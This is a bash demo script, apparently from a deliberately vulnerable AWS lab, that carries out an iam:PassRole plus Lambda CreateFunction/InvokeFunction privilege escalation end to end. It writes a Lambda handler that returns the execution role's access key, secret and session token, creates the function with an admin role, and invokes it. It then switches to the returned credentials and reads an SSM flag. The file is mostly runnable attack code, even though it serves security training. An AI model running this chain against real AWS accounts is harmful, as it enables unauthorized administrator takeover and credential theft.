#!/bin/bash

# Demo script for iam:PassRole + lambda:CreateFunction + lambda:InvokeFunction privilege escalation
# This scenario demonstrates how a user with PassRole, CreateFunction, and InvokeFunction can escalate to admin


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-lambda-001-to-admin-starting-user"
ADMIN_ROLE="pl-prod-lambda-001-to-admin-target-role"
LAMBDA_FUNCTION_NAME="pl-lambda-001-credential-extractor"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}IAM PassRole + Lambda CreateFunction + InvokeFunction Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_lambda_001_iam_passrole_lambda_createfunction_lambda_invokefunction.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials from the grouped output
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Configure AWS credentials with starting user and verify identity
echo -e "${YELLOW}Step 2: Configuring AWS CLI with starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

# Verify starting user identity
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [EXPLOIT] Step 4: Confirm starting principal cannot read the SSM flag
echo -e "${YELLOW}Step 4: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
use_starting_creds
echo "Attempting to read the CTF flag (should fail — starting principal has no ssm:GetParameter)..."
FLAG_PARAM_NAME="/pathfinding-labs/flags/lambda-001-to-admin"
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [EXPLOIT] Step 5: Prepare Lambda function payload
echo -e "${YELLOW}Step 5: Preparing Lambda function to extract admin credentials${NC}"
echo "Creating Python function that will extract credentials from the admin role..."

# Create Lambda function code
cat > /tmp/lambda_function.py << 'EOF'
import json
import os

def lambda_handler(event, context):
    """
    Extract AWS credentials from the Lambda execution environment.
    When this function is executed with an admin role, it will have admin credentials.
    """
    return {
        'statusCode': 200,
        'body': json.dumps({
            'AWS_ACCESS_KEY_ID': os.environ.get('AWS_ACCESS_KEY_ID'),
            'AWS_SECRET_ACCESS_KEY': os.environ.get('AWS_SECRET_ACCESS_KEY'),
            'AWS_SESSION_TOKEN': os.environ.get('AWS_SESSION_TOKEN'),
            'message': 'Successfully retrieved admin credentials!'
        })
    }
EOF

# Create a zip file
cd /tmp
zip -q lambda_function.zip lambda_function.py
cd - > /dev/null

echo -e "${GREEN}✓ Lambda function payload prepared${NC}\n"

# [EXPLOIT] Step 6: Create Lambda function with admin role (PassRole escalation)
echo -e "${YELLOW}Step 6: Creating Lambda function with admin role${NC}"
use_starting_creds
echo "This is the privilege escalation vector - passing the admin role to Lambda..."
ADMIN_ROLE_ARN="arn:aws:iam::${ACCOUNT_ID}:role/${ADMIN_ROLE}"
echo "Admin Role ARN: $ADMIN_ROLE_ARN"

show_attack_cmd "Attacker" "aws lambda create-function --region $AWS_REGION --function-name $LAMBDA_FUNCTION_NAME --runtime python3.11 --role $ADMIN_ROLE_ARN --handler lambda_function.lambda_handler --zip-file fileb:///tmp/lambda_function.zip --timeout 30 --output json"
LAMBDA_RESULT=$(aws lambda create-function \
    --region $AWS_REGION \
    --function-name "$LAMBDA_FUNCTION_NAME" \
    --runtime "python3.11" \
    --role "$ADMIN_ROLE_ARN" \
    --handler "lambda_function.lambda_handler" \
    --zip-file "fileb:///tmp/lambda_function.zip" \
    --timeout 30 \
    --output json)

if [ $? -eq 0 ]; then
    FUNCTION_ARN=$(echo "$LAMBDA_RESULT" | jq -r '.FunctionArn')
    echo "Function ARN: $FUNCTION_ARN"
    echo -e "${GREEN}✓ Successfully created Lambda function with admin role!${NC}"
else
    echo -e "${RED}Error: Failed to create Lambda function${NC}"
    rm -f /tmp/lambda_function.py /tmp/lambda_function.zip
    exit 1
fi
echo ""

# [EXPLOIT] Step 7: Wait for Lambda function to be ready
echo -e "${YELLOW}Step 7: Waiting for Lambda function to be ready${NC}"
echo "Allowing time for Lambda function initialization..."
sleep 15
echo -e "${GREEN}✓ Lambda function ready${NC}\n"

# [EXPLOIT] Step 8: Invoke the Lambda function to extract credentials
echo -e "${YELLOW}Step 8: Invoking Lambda function to extract admin credentials${NC}"
use_starting_creds
echo "Invoking function: $LAMBDA_FUNCTION_NAME"

show_attack_cmd "Attacker" "aws lambda invoke --region $AWS_REGION --function-name $LAMBDA_FUNCTION_NAME --payload '{}' /tmp/response.json --output json"
aws lambda invoke \
    --region $AWS_REGION \
    --function-name "$LAMBDA_FUNCTION_NAME" \
    --payload '{}' \
    /tmp/response.json \
    --output json > /dev/null

if [ $? -eq 0 ]; then
    echo -e "${GREEN}✓ Lambda function invoked successfully${NC}"
    echo ""
    echo "Response from Lambda function:"
    cat /tmp/response.json | jq '.'
    echo ""
else
    echo -e "${RED}Error: Failed to invoke Lambda function${NC}"
    rm -f /tmp/lambda_function.py /tmp/lambda_function.zip /tmp/response.json
    exit 1
fi

# [EXPLOIT] Step 9: Extract and parse admin credentials from response
echo -e "${YELLOW}Step 9: Extracting admin credentials from Lambda response${NC}"

# Parse the nested JSON response
RESPONSE_BODY=$(cat /tmp/response.json | jq -r '.body' 2>/dev/null)

if [ -z "$RESPONSE_BODY" ] || [ "$RESPONSE_BODY" = "null" ]; then
    echo -e "${RED}Error: Could not extract response body from Lambda${NC}"
    echo "Raw response:"
    cat /tmp/response.json
    rm -f /tmp/lambda_function.py /tmp/lambda_function.zip /tmp/response.json
    exit 1
fi

# Parse the body which is also JSON
ADMIN_ACCESS_KEY=$(echo "$RESPONSE_BODY" | jq -r '.AWS_ACCESS_KEY_ID' 2>/dev/null)
ADMIN_SECRET_KEY=$(echo "$RESPONSE_BODY" | jq -r '.AWS_SECRET_ACCESS_KEY' 2>/dev/null)
ADMIN_SESSION_TOKEN=$(echo "$RESPONSE_BODY" | jq -r '.AWS_SESSION_TOKEN' 2>/dev/null)

if [ -z "$ADMIN_ACCESS_KEY" ] || [ "$ADMIN_ACCESS_KEY" = "null" ]; then
    echo -e "${RED}Error: Could not extract admin credentials from response${NC}"
    rm -f /tmp/lambda_function.py /tmp/lambda_function.zip /tmp/response.json
    exit 1
fi

echo "Extracted credentials:"
echo "Access Key ID: ${ADMIN_ACCESS_KEY:0:20}..."
echo "Secret Access Key: ${ADMIN_SECRET_KEY:0:20}..."
echo "Session Token: ${ADMIN_SESSION_TOKEN:0:20}..."
echo -e "${GREEN}✓ Successfully extracted admin credentials${NC}\n"

# [EXPLOIT] Step 10: Switch to admin credentials (dynamic role session from Lambda)
echo -e "${YELLOW}Step 10: Switching to admin credentials${NC}"
export AWS_ACCESS_KEY_ID=$ADMIN_ACCESS_KEY
export AWS_SECRET_ACCESS_KEY=$ADMIN_SECRET_KEY
export AWS_SESSION_TOKEN=$ADMIN_SESSION_TOKEN
# Keep region consistent
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
ADMIN_IDENTITY=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "New identity: $ADMIN_IDENTITY"
echo -e "${GREEN}✓ Successfully switched to admin credentials${NC}\n"

# [EXPLOIT] Step 11: Verify admin access (using dynamic admin role session creds)
echo -e "${YELLOW}Step 11: Verifying administrator access${NC}"
echo "Attempting to list IAM users..."

echo -e "${YELLOW}Step 12: Escalation is proven by the CTF flag capture step (below)${NC}"
    echo ""

# Clean up temporary files
rm -f /tmp/lambda_function.py /tmp/lambda_function.zip /tmp/response.json

# [EXPLOIT] Step 12: Capture the CTF flag
# The admin role credentials obtained from Lambda grant ssm:GetParameter implicitly
# via AdministratorAccess. Use the currently active admin session to read the flag.
echo -e "${YELLOW}Step 12: Capturing CTF flag from SSM Parameter Store${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/lambda-001-to-admin"
show_attack_cmd "Attacker (admin role)" "aws ssm get-parameter --name $FLAG_PARAM_NAME --query 'Parameter.Value' --output text"
FLAG_VALUE=$(aws ssm get-parameter --region "$AWS_REGION" --name "$FLAG_PARAM_NAME" --query 'Parameter.Value' --output text 2>/dev/null)

if [ -n "$FLAG_VALUE" ] && [ "$FLAG_VALUE" != "None" ]; then
    echo -e "${GREEN}✓ Flag captured: ${FLAG_VALUE}${NC}"
else
    echo -e "${RED}✗ Failed to read flag from $FLAG_PARAM_NAME${NC}"
    exit 1
fi
echo ""

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER (with iam:PassRole, lambda:CreateFunction, lambda:InvokeFunction)"
echo "2. Created Lambda function and passed admin role to it"
echo "3. Invoked Lambda function to extract admin credentials"
echo "4. Used extracted credentials to gain admin access"
echo "5. Achieved: Administrator Access"
echo "6. Captured CTF flag from SSM Parameter Store: $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (PassRole + CreateFunction) → Lambda with $ADMIN_ROLE"
echo "  → (InvokeFunction) → Extract Credentials → Admin"
echo "  → (ssm:GetParameter) → CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Lambda Function: $LAMBDA_FUNCTION_NAME"
echo "- Function Role: $ADMIN_ROLE"

echo -e "\n${RED}⚠ Warning: The Lambda function is still deployed${NC}"
echo -e "${RED}⚠ Lambda functions incur charges when invoked${NC}"
echo ""
echo -e "${YELLOW}To clean up and restore the original state:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
